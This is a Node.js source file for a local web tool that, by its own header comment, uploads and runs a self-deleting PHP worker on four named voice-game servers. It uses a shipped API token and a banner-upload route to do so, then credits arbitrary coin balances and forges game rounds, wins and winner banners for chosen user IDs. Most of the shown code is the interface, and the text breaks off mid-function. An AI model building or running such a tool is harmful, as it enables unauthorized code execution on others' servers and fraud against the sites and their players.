/* Fairy Star — local game-coins & state management tool.
   Run:  node tool.mjs      then open http://127.0.0.1:8791
   Each run uploads a one-shot PHP worker, executes it, and the worker deletes
   itself. Nothing stays on the server. */
import http from 'node:http';
import { readFileSync } from 'node:fs';
import { randomBytes } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const NODE_MAJOR = Number(process.versions.node.split('.')[0]);
if (NODE_MAJOR < 18) {
  console.error('Node.js 18 or newer is required (Termux: pkg install nodejs).');
  process.exit(1);
}

const SERVERS = {
  fairystar: {
    id: 'fairystar',
    label: 'Fairy Star',
    domain: 'fairystarvoice.online',
    baseUrl: 'https://fairystarvoice.online',
    defaultUid: '90073882',
  },
  sukoonstar: {
    id: 'sukoonstar',
    label: 'Sukoon Star',
    domain: 'sukoonstar.online',
    baseUrl: 'https://sukoonstar.online',
    defaultUid: '10039044',
  },
  bigstar: {
    id: 'bigstar',
    label: 'Big Star',
    domain: 'bigstarvoice.online',
    baseUrl: 'https://bigstarvoice.online',
    defaultUid: '',
  },
  kingstar: {
    id: 'kingstar',
    label: 'King Star',
    domain: 'kingstarvoice.online',
    baseUrl: 'https://kingstarvoice.online',
    defaultUid: '80086938',
  },
};

function resolveServer(keyOrDomain) {
  const raw = String(keyOrDomain || process.env.TARGET_SERVER || 'fairystar').trim().toLowerCase();
  for (const s of Object.values(SERVERS)) {
    if (s.id === raw || s.domain === raw || s.baseUrl.toLowerCase() === raw.replace(/\/+$/, '')) {
      return s;
    }
  }
  return SERVERS.fairystar;
}

const DEFAULT_SERVER = resolveServer();
const PORT = Number(process.env.PORT || 8791);
const HOST = process.env.HOST || '127.0.0.1';
const HERE = path.dirname(fileURLToPath(import.meta.url));

// Games are fetched in real time from the selected server (/games) — no hardcoded catalogue.

// Shared API token the app itself ships (used for the banner upload transport
// and user lookups). It is not a secret in this codebase.
const APP_API_TOKEN = 'mySuperSecretStaticToken123';

function page() {
  const serversJson = JSON.stringify(SERVERS);
  const defaultServerId = DEFAULT_SERVER.id;
  return `<!doctype html><html><head><meta charset="utf-8"><title>Game Coins &amp; State Management</title>
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<style>
:root{--bg:#0f1419;--panel:#161c24;--line:#27313d;--text:#e6edf3;--muted:#8b98a5;--accent:#58a6ff;--ok:#3fb950;--bad:#f85149;--gold:#e3b341;--diamond:#38bdf8;--tag-lcc:#00b4d8;--tag-hp:#9d4edd}
*{box-sizing:border-box}
html{-webkit-text-size-adjust:100%}
body{margin:0;background:var(--bg);color:var(--text);font:15px/1.5 system-ui,Segoe UI,Roboto,sans-serif;padding:16px;padding-left:max(16px,env(safe-area-inset-left));padding-right:max(16px,env(safe-area-inset-right));padding-bottom:max(16px,env(safe-area-inset-bottom));overflow-x:hidden}
.wrap{max-width:980px;margin:0 auto}

/* Tool Header */
.tool-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:14px;border-bottom:1px solid var(--line);padding-bottom:12px;flex-wrap:wrap;gap:12px}
.tool-title h1{font-size:clamp(1.15rem,4vw,1.4rem);line-height:1.25;margin:0 0 4px}
.tool-title p{color:var(--muted);font-size:13px;margin:0}
.server-box{display:flex;flex-direction:column;gap:4px;min-width:260px}
.server-row{display:flex;align-items:center;gap:8px}
.server-row select{min-height:38px;padding:6px 10px;font-size:13.5px;font-weight:600}
.srv-pill{font-size:11.5px;padding:3px 9px;border-radius:999px;border:1px solid var(--line);background:#0d1117;color:var(--muted);display:inline-flex;align-items:center;gap:6px;white-space:nowrap}
.srv-pill.ok{color:var(--ok);border-color:rgba(63,185,80,0.35);background:rgba(63,185,80,0.08)}
.srv-pill.warn{color:#f0b429;border-color:rgba(240,180,41,0.35);background:rgba(240,180,41,0.08)}
.srv-pill.bad{color:var(--bad);border-color:rgba(248,81,73,0.35);background:rgba(248,81,73,0.08)}

/* Wallet Status Ribbon */
.wallet-ribbon{display:grid;grid-template-columns:auto 1fr 1fr 1fr;gap:10px;background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:12px;margin-bottom:16px;align-items:center}
.user-card{display:flex;align-items:center;gap:10px;padding-right:12px;border-right:1px solid var(--line)}
.user-avatar{width:42px;height:42px;border-radius:50%;object-fit:cover;background:#0d1117;border:2px solid var(--line)}
.user-info{display:flex;flex-direction:column;gap:2px}
.user-name{font-weight:700;font-size:14px;color:var(--text);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:140px}
.user-meta{font-size:11px;color:var(--muted);display:flex;gap:4px;align-items:center}
.user-pill{background:#0d1117;border:1px solid var(--line);border-radius:10px;padding:1px 6px;font-family:monospace}
.stat-card{display:flex;flex-direction:column;gap:2px}
.stat-label{font-size:11px;color:var(--muted);text-transform:uppercase;letter-spacing:0.5px}
.stat-val{font-size:15px;font-weight:700;font-family:monospace}
.stat-val.gold{color:var(--gold)}
.stat-val.diamond{color:var(--diamond)}
.stat-val.lvl{color:#a78bfa}

/* Form Panel */
.panel{background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:16px;margin-bottom:16px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,170px),1fr));gap:12px}
label{display:block;font-size:12px;color:var(--muted);margin-bottom:4px;font-weight:600}
input,button,select{font:inherit;font-size:15px;background:#0d1117;color:var(--text);border:1px solid var(--line);border-radius:8px;padding:10px 12px;min-height:42px;width:100%}
input:focus,select:focus{border-color:var(--accent);outline:none}
button{background:var(--accent);color:#06121f;border:0;font-weight:700;cursor:pointer;transition:background .15s}
button:hover{opacity:.92}
button.secondary{background:#22303d;color:var(--text)}
button.secondary:hover{background:#2a3a49}
button.pill-btn{background:#161f28;color:var(--text);border:1px solid var(--line);border-radius:14px;font-size:12px;padding:3px 10px;min-height:auto;cursor:pointer;width:auto}
button.pill-btn:hover{border-color:var(--accent);color:var(--accent)}
button:disabled{opacity:.55;cursor:wait}

/* Round ID Box */
.round-box{grid-column:1/-1;background:#0d1117;border:1px solid var(--line);border-radius:8px;padding:12px}

/* Game Browser / Selection Grid */
#games{display:grid;grid-template-columns:repeat(auto-fill,minmax(min(100%,190px),1fr));gap:6px;max-height:min(44vh,300px);overflow:auto;-webkit-overflow-scrolling:touch;border:1px solid var(--line);border-radius:10px;padding:8px;margin-top:6px}
.g{display:flex;align-items:center;gap:8px;font-size:12.5px;padding:6px 8px;border-radius:6px;min-width:0;min-height:42px;line-height:1.3;cursor:pointer}
.g:hover{background:#1b2530}
.g input{width:18px;height:18px;flex:0 0 auto;accent-color:var(--accent)}
.g img{width:22px;height:22px;flex:0 0 auto;border-radius:4px;object-fit:cover;background:#222}
.g span{min-width:0;overflow-wrap:anywhere}
.badge{font-size:10px;padding:2px 5px;border-radius:4px;font-weight:600;display:inline-block;margin-right:4px;flex:0 0 auto}
.badge-lcc{background:rgba(0,180,216,0.18);color:var(--tag-lcc);border:1px solid rgba(0,180,216,0.35)}
.badge-hp{background:rgba(157,78,221,0.18);color:var(--tag-hp);border:1px solid rgba(157,78,221,0.35)}
.badge-wg{background:rgba(63,185,80,0.18);color:var(--ok);border:1px solid rgba(63,185,80,0.35)}
.badge-fs{background:rgba(227,179,65,0.18);color:var(--gold);border:1px solid rgba(227,179,65,0.35)}
.badge-sud{background:rgba(88,166,255,0.18);color:var(--accent);border:1px solid rgba(88,166,255,0.35)}
.badge-hot{background:rgba(248,81,73,0.18);color:#ff7b72;border:1px solid rgba(248,81,73,0.35);margin-left:auto}
.g-order{font-size:11px;color:var(--muted);font-family:monospace;min-width:24px;flex:0 0 auto}
.games-empty{grid-column:1/-1;padding:18px;text-align:center;color:var(--muted);font-size:13px;display:flex;flex-direction:column;align-items:center;gap:8px}
.games-empty button{width:auto;min-height:34px;padding:4px 14px;font-size:12.5px}

.hint{color:var(--muted);font-size:12px}
.games-head{display:flex;justify-content:space-between;align-items:center;margin-top:14px;gap:10px;flex-wrap:wrap}
.games-head .filter-row{display:flex;gap:6px;flex:1 1 260px;max-width:480px;flex-wrap:wrap}
.games-head .filter-row input{flex:1 1 120px;min-width:0}
.games-head .filter-row select{width:auto;flex:0 0 auto;min-height:42px;padding:6px 10px;font-size:13px}
.games-head .filter-row button{width:auto;flex:0 0 auto;min-width:54px}
.cat-tabs{display:flex;gap:4px;margin-top:4px;flex-wrap:wrap}
.cat-tabs button{width:auto;padding:3px 10px;font-size:11px;border-radius:14px;min-height:auto}

.actions{display:flex;gap:10px;margin-top:14px;flex-wrap:wrap}
.actions button{width:auto;flex:1 1 200px;max-width:320px}
#out{margin-top:16px;white-space:pre-wrap;overflow-wrap:anywhere;overflow-x:auto;-webkit-overflow-scrolling:touch;background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:14px;min-height:50px}
.ok{color:var(--ok)}.bad{color:var(--bad)}
table{border-collapse:collapse;width:100%;margin-top:10px;font-size:13px}
td,th{border-bottom:1px solid var(--line);padding:7px 8px;text-align:left;overflow-wrap:anywhere}
code{background:#0d1117;border:1px solid var(--line);border-radius:4px;padding:1px 5px;font-size:12px;font-family:monospace}

@media(max-width:768px){
  body{padding:12px}
  .wallet-ribbon{grid-template-columns:1fr 1fr}
  .user-card{border-right:none;grid-column:1/-1;border-bottom:1px solid var(--line);padding-bottom:10px}
  .grid{grid-template-columns:1fr;gap:10px}
  #games{grid-template-columns:1fr;max-height:44vh}
  .games-head{align-items:stretch}
  .games-head .filter-row{max-width:none}
  .games-head .filter-row button{width:auto;min-width:64px;flex:0 0 auto}
  .actions{flex-direction:column}
  .actions button{width:100%;max-width:none}
  table{display:block;overflow-x:auto}
}
</style></head><body><div class="wrap">

<!-- App Header -->
<div class="tool-header">
  <div class="tool-title">
    <h1><span>🎮</span> <span id="brandTitle">Fairy Star</span> — Game Coins &amp; State Management</h1>
    <p>Processes authentic gameplay states, single/multi bets, and custom round IDs directly into <code id="activeDomainBadge">fairystarvoice.online</code></p>
  </div>
  <div class="server-box">
    <label for="serverSelect" style="margin:0;font-size:11px">Target Server Environment</label>
    <div class="server-row">
      <select id="serverSelect" onchange="switchServer()">
        <option value="fairystar">Fairy Star (fairystarvoice.online)</option>
        <option value="sukoonstar">Sukoon Star (sukoonstar.online)</option>
        <option value="bigstar">Big Star (bigstarvoice.online)</option>
        <option value="kingstar">King Star (kingstarvoice.online)</option>
      </select>
      <span id="serverStatusBadge" class="srv-pill" onclick="recheckStatus()" title="Tap to re-check" style="cursor:pointer">Checking...</span>
    </div>
  </div>
</div>

<!-- Real-Time Wallet Status Ribbon -->
<div class="wallet-ribbon">
  <div class="user-card">
    <img id="uAvatar" class="user-avatar" src="https://fairystarvoice.online/uploads/profiles/default.png" alt="">
    <div class="user-info">
      <div class="user-name" id="uName">Loading...</div>
      <div class="user-meta">
        <span class="user-pill" id="uIdBadge">ID: —</span>
        <span class="user-pill" id="uCountryBadge">—</span>
      </div>
    </div>
  </div>
  <div class="stat-card">
    <div class="stat-label">🟡 Gold Balance</div>
    <div class="stat-val gold" id="uGold">0.00</div>
  </div>
  <div class="stat-card">
    <div class="stat-label">💎 Diamond Balance</div>
    <div class="stat-val diamond" id="uDiamond">0.00</div>
  </div>
  <div class="stat-card">
    <div class="stat-label">🏆 Game Level</div>
    <div class="stat-val lvl" id="uLvl">Lvl 0 (0)</div>
  </div>
</div>

<!-- Main Game Management Form -->
<div class="panel">
<div class="grid">
  <div>
    <label>User ID</label>
    <div style="display:flex;gap:6px">
      <input id="uid" value="90073882" placeholder="90073882" inputmode="numeric" onchange="refreshWallet()">
      <button type="button" class="secondary" style="width:auto;flex:0 0 auto;padding:0 12px" onclick="refreshWallet()">Load</button>
    </div>
  </div>
  <div><label id="amountLabel">Coins to earn (net)</label><input id="amount" placeholder="5000000" inputmode="numeric"></div>
  <div><label>Quick Coin Preset</label><select id="amountPreset" onchange="applyAmountPreset()">
    <option value="">-- Choose preset or type --</option>
    <option value="50000">50,000</option>
    <option value="100000">100,000</option>
    <option value="200000">200,000</option>
    <option value="500000">500,000</option>
    <option value="750000">750,000 (Greedy Lion match)</option>
    <option value="1000000">1,000,000 (1M)</option>
    <option value="2000000">2,000,000 (2M)</option>
    <option value="3894500">3,894,500 (Matches recent play)</option>
    <option value="5000000">5,000,000 (5M)</option>
    <option value="10000000">10,000,000 (10M)</option>
    <option value="20000000">20,000,000 (20M)</option>
    <option value="50000000">50,000,000 (50M)</option>
  </select></div>

  <!-- Custom Mobile Game Round ID Input -->
  <div class="round-box">
    <label style="color:var(--accent);display:flex;justify-content:space-between;align-items:center">
      <span>🎯 Game Round ID (Mobile Screen Number)</span>
      <span class="hint" style="color:var(--muted)">Optional: Leave blank for auto round number</span>
    </label>
    <div style="display:flex;gap:8px">
      <input id="round_id" placeholder="e.g. 796, 674, 812 (as shown on mobile game screen)" style="font-family:monospace;font-size:15px;font-weight:700">
      <button type="button" class="secondary" style="width:auto;flex:0 0 auto" onclick="document.getElementById('round_id').value=''">Clear</button>
    </div>
    <div id="quickRoundPresets" style="display:flex;gap:6px;margin-top:8px;align-items:center;flex-wrap:wrap">
      <span class="hint">Quick Round Presets: loading live games…</span>
    </div>
  </div>

  <div id="stakeWrap"><label>Realistic Bet Stake / Round</label><select id="stake_per_round">
    <option value="0">Auto Realistic (Balance-paced)</option>
    <option value="10000">10,000 / round</option>
    <option value="20000">20,000 / round</option>
    <option value="50000">50,000 / round</option>
    <option value="100000" selected>100,000 / round (Standard)</option>
    <option value="200000">200,000 / round</option>
    <option value="500000">500,000 / round</option>
  </select></div>

  <div><label>Bet mode</label><select id="mode" onchange="toggleMode()">
    <option value="multi">Multi-round history</option>
    <option value="single">Single bet</option>
  </select></div>

  <div id="singleGameWrap" style="display:none"><label>Single-bet game</label>
    <select id="singleGame"></select></div>
  <div id="singleResultWrap" style="display:none"><label>Single-bet result</label>
    <select id="singleResult"><option value="win">Win</option><option value="loss">Loss</option></select></div>

  <div id="roundsWrap"><label>Rounds (4–40)</label><input id="rounds" value="10" inputmode="numeric"></div>
  <div><label>Room ID (optional)</label><input id="room" placeholder="0" inputmode="numeric"></div>

  <div><label>Winner banner</label><select id="bmode">
    <option value="auto">Auto (50k rule)</option>
    <option value="always">Always (even below 50k)</option>
    <option value="off">Off</option>
  </select></div>
  <div><label>Max banners</label><select id="bmax">
    <option value="1">1</option><option value="2">2</option><option value="3">3</option>
  </select></div>
  <div><label>Which win</label><select id="bpick">
    <option value="biggest">Biggest win</option>
    <option value="first">First win</option>
    <option value="all">Every win (up to max)</option>
  </select></div>
</div>

<div id="gamesHeader" class="games-head">
  <div>
    <label style="margin:0">Games used for the record (<span id="catTotal">0</span>)
      <span id="gamesSource" class="srv-pill" style="margin-left:6px">fetching…</span>
    </label>
    <div class="cat-tabs" id="catTabs"></div>
  </div>
  <div class="filter-row">
    <input id="filter" placeholder="filter games" aria-label="Filter games" oninput="renderGames()">
    <select id="sortMode" onchange="renderGames();fillSingleGames(true)" aria-label="Game order">
      <option value="server">Server Order</option>
      <option value="hot">Hot / Featured</option>
      <option value="id">Game ID</option>
      <option value="name">Name (A–Z)</option>
    </select>
    <button type="button" class="secondary" onclick="loadLiveGames(true)">refresh</button>
    <button type="button" class="secondary" onclick="selAll(true)">all</button>
    <button type="button" class="secondary" onclick="selAll(false)">none</button>
  </div>
</div>
<div id="games"></div>
<p class="hint" id="count">0 selected</p>

<div class="actions">
  <button id="go" onclick="run()">⚡ Create Game State &amp; Send Coins</button>
  <button type="button" class="secondary" onclick="openUi()">Open server UI (browser form)</button>
  <button type="button" class="secondary" onclick="delUi()">Delete server file</button>
</div>
<div id="uiout" class="hint" style="margin-top:10px"></div>
<div id="out" aria-live="polite">Ready.</div>
</div>

<script>
const SERVERS = ${serversJson};
let GAMES = [];
let GAMES_META = { source: 'loading', count: 0, error: null };
let liveGamesReqId = 0;
let currentServer = localStorage.getItem('gc_active_server') || '${defaultServerId}';
if (!SERVERS[currentServer]) currentServer = '${defaultServerId}';
let selected = new Set();
let currentCat = 'all';

function activeServer(){
  return SERVERS[currentServer] || SERVERS.fairystar;
}

function resolveImg(img){
  if(!img) return activeServer().baseUrl + '/uploads/profiles/default.png';
  if(img.startsWith('http://') || img.startsWith('https://')) return img;
  return activeServer().baseUrl + (img.startsWith('/') ? '' : '/') + img;
}

function saveServerUid(serverId, uid){
  try {
    const map = JSON.parse(localStorage.getItem('gc_server_uids') || '{}');
    map[serverId] = uid;
    localStorage.setItem('gc_server_uids', JSON.stringify(map));
  } catch {}
}

function loadServerUid(serverId){
  try {
    const map = JSON.parse(localStorage.getItem('gc_server_uids') || '{}');
    if (typeof map[serverId] === 'string') return map[serverId];
  } catch {}
  return SERVERS[serverId]?.defaultUid ?? '';
}

function resetWalletRibbon(msg){
  document.getElementById('uAvatar').src = activeServer().baseUrl + '/uploads/profiles/default.png';
  document.getElementById('uName').textContent = msg || 'No account loaded';
  const uidVal = document.getElementById('uid').value.trim();
  document.getElementById('uIdBadge').textContent = 'ID: ' + (uidVal || '—');
  document.getElementById('uCountryBadge').textContent = '—';
  document.getElementById('uGold').textContent = '0.00';
  document.getElementById('uDiamond').textContent = '0.00';
  document.getElementById('uLvl').textContent = 'Lvl 0 (0)';
}

function updateServerHeader(){
  const srv = activeServer();
  document.getElementById('serverSelect').value = srv.id;
  document.getElementById('brandTitle').textContent = srv.label;
  document.getElementById('activeDomainBadge').textContent = srv.domain;
  document.title = srv.label + ' — Game Coins & State Management';
}

let statusBusy = false;

async function checkServerStatus(quick){
  if (statusBusy) return;
  statusBusy = true;
  const badge = document.getElementById('serverStatusBadge');
  // Keep the fast result visible while the slower worker probe runs.
  if (quick || !badge.textContent || badge.textContent === 'Checking...') {
    badge.className = 'srv-pill';
    badge.textContent = 'Checking...';
    badge.title = '';
  }
  try {
    const curUid = (document.getElementById('uid').value || '').trim();
    const qs = '/server_status?server=' + encodeURIComponent(currentServer) +
               '&uid=' + encodeURIComponent(curUid) + (quick ? '&quick=1' : '');
    const r = await fetch(qs);
    const d = await r.json();
    if (d.api_ok && d.upload_ok) {
      badge.className = 'srv-pill ok';
      badge.textContent = 'Online · worker OK';
      badge.title = 'API and one-shot worker both verified on ' + activeServer().domain;
    } else if (d.api_ok && d.quick) {
      badge.className = 'srv-pill warn';
      badge.textContent = 'API OK · worker…';
      badge.title = 'API reachable; testing the worker upload now';
    } else if (d.api_ok) {
      badge.className = 'srv-pill warn';
      badge.textContent = 'API OK · upload blocked';
      badge.title = d.upload_error || 'Worker upload failed';
    } else {
      badge.className = 'srv-pill bad';
      badge.textContent = 'Offline / unreachable';
      badge.title = (d.api_error || 'No response') + (d.upload_error ? ' | ' + d.upload_error : '');
    }
  } catch (e) {
    badge.className = 'srv-pill bad';
    badge.textContent = 'Status error';
    badge.title = String(e.message || e);
  } finally {
    statusBusy = false;
  }
}

function recheckStatus(){
  checkServerStatus(false);
}

function switchServer(){
  const prevUid = document.getElementById('uid').value.trim();
  saveServerUid(currentServer, prevUid);
  currentServer = document.getElementById('serverSelect').value;
  localStorage.setItem('gc_active_server', currentServer);
  lastUi = null;
  document.getElementById('uiout').textContent = '';
  const nextUid = loadServerUid(currentServer);
  document.getElementById('uid').value = nextUid;
  currentCat = 'all';
  selected.clear();
  GAMES = [];
  GAMES_META = { source: 'loading', count: 0, error: null };
  updateServerHeader();
  renderGames();
  fillSingleGames(true);
  renderQuickPresets();
  resetWalletRibbon(nextUid ? 'Loading account...' : 'Enter User ID for ' + activeServer().label);
  out('Switched server to <b>' + activeServer().label + '</b> (<code>' + activeServer().domain + '</code>).');
  checkServerStatus(true);
  loadLiveGames(true).then(() => checkServerStatus(false));
  if (nextUid) refreshWallet();
}

function setCategory(cat){
  currentCat = cat;
  renderGames();
}

const PROVIDER_SHORT = { leadercc: 'LCC', hiveplay: 'HP', wavegames: 'WG', fahswe: 'FS', sud: 'SUD' };
const PROVIDER_LABEL = { leadercc: 'LeaderCC', hiveplay: 'HivePlay', wavegames: 'WaveGames', fahswe: 'Fahswe', sud: 'SUD' };
const BADGE_CLASS = { leadercc: 'badge-lcc', hiveplay: 'badge-hp', wavegames: 'badge-wg', fahswe: 'badge-fs', sud: 'badge-sud' };

function providerShort(p) { return PROVIDER_SHORT[p] || String(p || '?').slice(0, 3).toUpperCase(); }
function providerLabel(p) { return PROVIDER_LABEL[p] || p; }
function badgeClass(p) { return BADGE_CLASS[p] || 'badge-hp'; }

function getOrderedGames(){
  const mode = (document.getElementById('sortMode')?.value || 'server');
  const list = [...GAMES];
  if (mode === 'hot') {
    list.sort((a, b) => {
      const ha = a.isHot ? 0 : 1;
      const hb = b.isHot ? 0 : 1;
      if (ha !== hb) return ha - hb;
      const ra = Number.isFinite(Number(a.hotRank)) ? Number(a.hotRank) : 999;
      const rb = Number.isFinite(Number(b.hotRank)) ? Number(b.hotRank) : 999;
      if (ra !== rb) return ra - rb;
      return (a._idx ?? 0) - (b._idx ?? 0);
    });
  } else if (mode === 'id') {
    list.sort((a, b) => {
      const na = Number(a.id), nb = Number(b.id);
      if (Number.isFinite(na) && Number.isFinite(nb) && na !== nb) return na - nb;
      return String(a.id).localeCompare(String(b.id));
    });
  } else if (mode === 'name') {
    list.sort((a, b) => String(a.name).localeCompare(String(b.name)) || ((a._idx ?? 0) - (b._idx ?? 0)));
  } else {
    list.sort((a, b) => (a._idx ?? 0) - (b._idx ?? 0));
  }
  return list;
}

function renderQuickPresets(){
  const wrap = document.getElementById('quickRoundPresets');
  if (!wrap) return;
  const presets = [
    { rid: '796', match: ['monkey wheel'] },
    { rid: '674', match: ['greedy lion', 'lion ferris wheel', 'greedylion'] },
    { rid: '812', match: ['fruit 77', 'fruit party'] },
    { rid: '540', match: ['racingcar', 'speed racing', 'racing'] },
  ];
  const buttons = presets.map(p => {
    const found = GAMES.find(g => p.match.some(m => g.name.toLowerCase().includes(m)));
    if (!found) {
      return '<button type="button" class="pill-btn" onclick="quickSetRound(\'' + p.rid + '\', \'\')">#' + p.rid + '</button>';
    }
    const safeName = found.name.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    const safeId = String(found.id).replace(/'/g, "\\'");
    return '<button type="button" class="pill-btn" onclick="quickSetRound(\'' + p.rid + '\', \'' + safeId + '\')">' + p.rid + ' (' + safeName + ')</button>';
  }).join('');
  wrap.innerHTML = '<span class="hint" style="margin-right:4px">Quick Round Presets:</span>' + buttons +
    '<span class="hint" style="margin-left:auto">Internal 32-char Order ID generated automatically</span>';
}

function renderCatTabs(){
  const box = document.getElementById('catTabs');
  if(!box) return;
  const counts = {};
  GAMES.forEach(g => { counts[g.provider] = (counts[g.provider] || 0) + 1; });
  const order = ['all', 'leadercc', 'hiveplay', 'wavegames', 'fahswe', 'sud'].filter(p => p === 'all' || counts[p]);
  if (currentCat !== 'all' && !counts[currentCat]) currentCat = 'all';
  box.innerHTML = order.map(p => {
    const n = p === 'all' ? GAMES.length : counts[p];
    const cls = currentCat === p ? '' : 'secondary';
    const label = p === 'all' ? 'All' : providerLabel(p);
    return '<button type="button" class="' + cls + '" data-cat="' + p + '" onclick="setCategory(this.dataset.cat)">' + label + ' (' + n + ')</button>';
  }).join('');
  const total = document.getElementById('catTotal');
  if(total) total.textContent = GAMES.length;
}

function renderGames(){
  const f = (document.getElementById('filter').value || '').toLowerCase();
  const box = document.getElementById('games'); box.innerHTML='';
  if (!GAMES.length) {
    const empty = document.createElement('div');
    empty.className = 'games-empty';
    if (GAMES_META.source === 'loading') {
      empty.textContent = 'Fetching live games from ' + activeServer().domain + '…';
    } else {
      const msg = document.createElement('div');
      msg.textContent = GAMES_META.error
        ? ('Failed to load live games from ' + activeServer().domain + ': ' + GAMES_META.error)
        : ('No enabled games returned by ' + activeServer().domain + '.');
      const retry = document.createElement('button');
      retry.type = 'button';
      retry.textContent = 'Retry live fetch';
      retry.onclick = () => loadLiveGames(true);
      empty.append(msg, retry);
    }
    box.append(empty);
    renderCatTabs();
    updateCount();
    return;
  }
  const ordered = getOrderedGames();
  const filtered = ordered.filter(g => {
    if(currentCat !== 'all' && g.provider !== currentCat) return false;
    return !f || g.name.toLowerCase().includes(f) || g.id.includes(f);
  });
  if (!filtered.length) {
    const empty = document.createElement('div');
    empty.className = 'games-empty';
    empty.textContent = 'No games match filter "' + f + '".';
    box.append(empty);
    renderCatTabs();
    updateCount();
    return;
  }
  filtered.forEach((g, idx) => {
    const d = document.createElement('label'); d.className='g';
    const cb = document.createElement('input'); cb.type='checkbox'; cb.checked = selected.has(g.id);
    cb.onchange = () => { cb.checked ? selected.add(g.id) : selected.delete(g.id); updateCount(); };
    const ord = document.createElement('span');
    ord.className = 'g-order';
    ord.textContent = '#' + (idx + 1);
    const img = document.createElement('img');
    img.src = resolveImg(g.image);
    img.loading = 'lazy';
    img.onerror = () => { img.onerror = null; img.src = activeServer().baseUrl + '/uploads/profiles/default.png'; };
    const tag = document.createElement('span');
    tag.className = 'badge ' + badgeClass(g.provider);
    tag.textContent = providerShort(g.provider);
    const s = document.createElement('span'); s.textContent = g.name + ' · ' + g.id;
    d.append(cb, ord, img, tag, s);
    if (g.isHot) {
      const hot = document.createElement('span');
      hot.className = 'badge badge-hot';
      hot.textContent = Number.isFinite(Number(g.hotRank)) && Number(g.hotRank) < 999 ? ('HOT #' + g.hotRank) : 'HOT';
      d.append(hot);
    }
    box.append(d);
  });
  renderCatTabs();
  updateCount();
}

async function loadLiveGames(force){
  const reqId = ++liveGamesReqId;
  const reqServer = currentServer;
  const badge = document.getElementById('gamesSource');
  if (!GAMES.length) {
    GAMES_META = { source: 'loading', count: 0, error: null };
    renderGames();
    fillSingleGames(true);
  }
  if(badge){ badge.textContent = 'fetching…'; badge.className = 'srv-pill'; badge.title = 'Fetching live catalogue from ' + activeServer().domain; }
  try{
    const r = await fetch('/games?server=' + encodeURIComponent(reqServer) + '&_t=' + Date.now(), { cache: 'no-store' });
    const d = await r.json();
    if (reqId !== liveGamesReqId || reqServer !== currentServer) return;
    if(!d.ok) throw new Error(d.error || 'fetch failed');
    const list = Array.isArray(d.games) ? d.games : [];
    GAMES = list.map((g, i) => ({ ...g, _idx: i }));
    GAMES_META = { source: 'live', count: GAMES.length, at: d.fetched_at, providers: d.providers || [], errors: d.provider_errors || {} };
    selected = new Set([...selected].filter(id => GAMES.some(g => g.id === id)));
    renderGames(); fillSingleGames(true); renderQuickPresets();
    if(badge){
      const errCount = Object.keys(d.provider_errors || {}).length;
      if (GAMES.length > 0) {
        const summary = (d.providers || []).map(p => providerShort(p) + ' ' + (d.provider_counts?.[p] ?? '')).join(' / ');
        badge.textContent = GAMES.length + ' live · ' + summary;
        badge.className = errCount ? 'srv-pill warn' : 'srv-pill ok';
      } else {
        badge.textContent = '0 live games';
        badge.className = 'srv-pill warn';
      }
      const errNote = errCount ? (' | Errors: ' + Object.entries(d.provider_errors).map(([k, v]) => k + '=' + v).join(', ')) : '';
      badge.title = 'Fetched live from ' + activeServer().domain + ' at ' + d.fetched_at + errNote;
    }
  }catch(e){
    if (reqId !== liveGamesReqId || reqServer !== currentServer) return;
    GAMES = [];
    selected.clear();
    GAMES_META = { source: 'error', count: 0, error: String(e.message || e) };
    renderGames(); fillSingleGames(true); renderQuickPresets();
    if(badge){
      badge.textContent = 'live fetch failed (' + String(e.message || e).slice(0, 50) + ')';
      badge.className = 'srv-pill bad';
      badge.title = String(e.message || e);
    }
  }
}

function updateCount(){ document.getElementById('count').textContent = selected.size + ' selected'; }

function fillSingleGames(force){
  const sel = document.getElementById('singleGame');
  if(!sel) return;
  if(sel.options.length && !force) return;
  const prev = sel.value;
  const ordered = getOrderedGames();
  if (!ordered.length) {
    sel.innerHTML = '<option value="">' + (GAMES_META.source === 'loading' ? 'Fetching live games…' : 'No live games available') + '</option>';
    return;
  }
  sel.innerHTML = ordered.map((g, i) => {
    const safeName = String(g.name).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    const safeId = String(g.id).replace(/"/g, '&quot;');
    return '<option value="'+safeId+'">#'+(i+1)+' ['+providerShort(g.provider)+'] '+safeName+' · '+safeId+'</option>';
  }).join('');
  if (prev && ordered.some(g => g.id === prev)) sel.value = prev;
}

function toggleMode(){
  const single = document.getElementById('mode').value === 'single';
  document.getElementById('singleGameWrap').style.display = single ? 'block' : 'none';
  document.getElementById('singleResultWrap').style.display = single ? 'block' : 'none';
  document.getElementById('roundsWrap').style.display = single ? 'none' : 'block';
  document.getElementById('gamesHeader').style.display = single ? 'none' : 'flex';
  document.getElementById('games').style.display = single ? 'none' : 'grid';
  document.getElementById('count').style.display = single ? 'none' : 'block';
  document.getElementById('amountLabel').textContent = single ? 'Win/loss amount (coins)' : 'Coins to earn (net)';
}

function applyAmountPreset(){
  const v = document.getElementById('amountPreset').value;
  if(v) document.getElementById('amount').value = v;
}

function quickSetRound(rid, gid){
  document.getElementById('round_id').value = rid;
  if(gid){
    document.getElementById('mode').value = 'single';
    toggleMode();
    document.getElementById('singleGame').value = gid;
  }
}

function selAll(v){
  if(v){
    GAMES.forEach(g => {
      if(currentCat === 'all' || g.provider === currentCat) selected.add(g.id);
    });
  } else {
    if(currentCat === 'all') selected.clear();
    else GAMES.filter(g => g.provider === currentCat).forEach(g => selected.delete(g.id));
  }
  renderGames();
}

function out(html, cls){ const o=document.getElementById('out'); o.className = cls||''; o.innerHTML = html; }

async function refreshWallet(){
  const uid = document.getElementById('uid').value.trim();
  saveServerUid(currentServer, uid);
  if (!uid) {
    resetWalletRibbon('Enter User ID for ' + activeServer().label);
    return;
  }
  resetWalletRibbon('Loading account...');
  try {
    const r = await fetch('/user_wallet', {
      method:'POST',
      headers:{'content-type':'application/json'},
      body: JSON.stringify({uid, server: currentServer})
    });
    const d = await r.json();
    if(d.ok && d.user){
      const u = d.user;
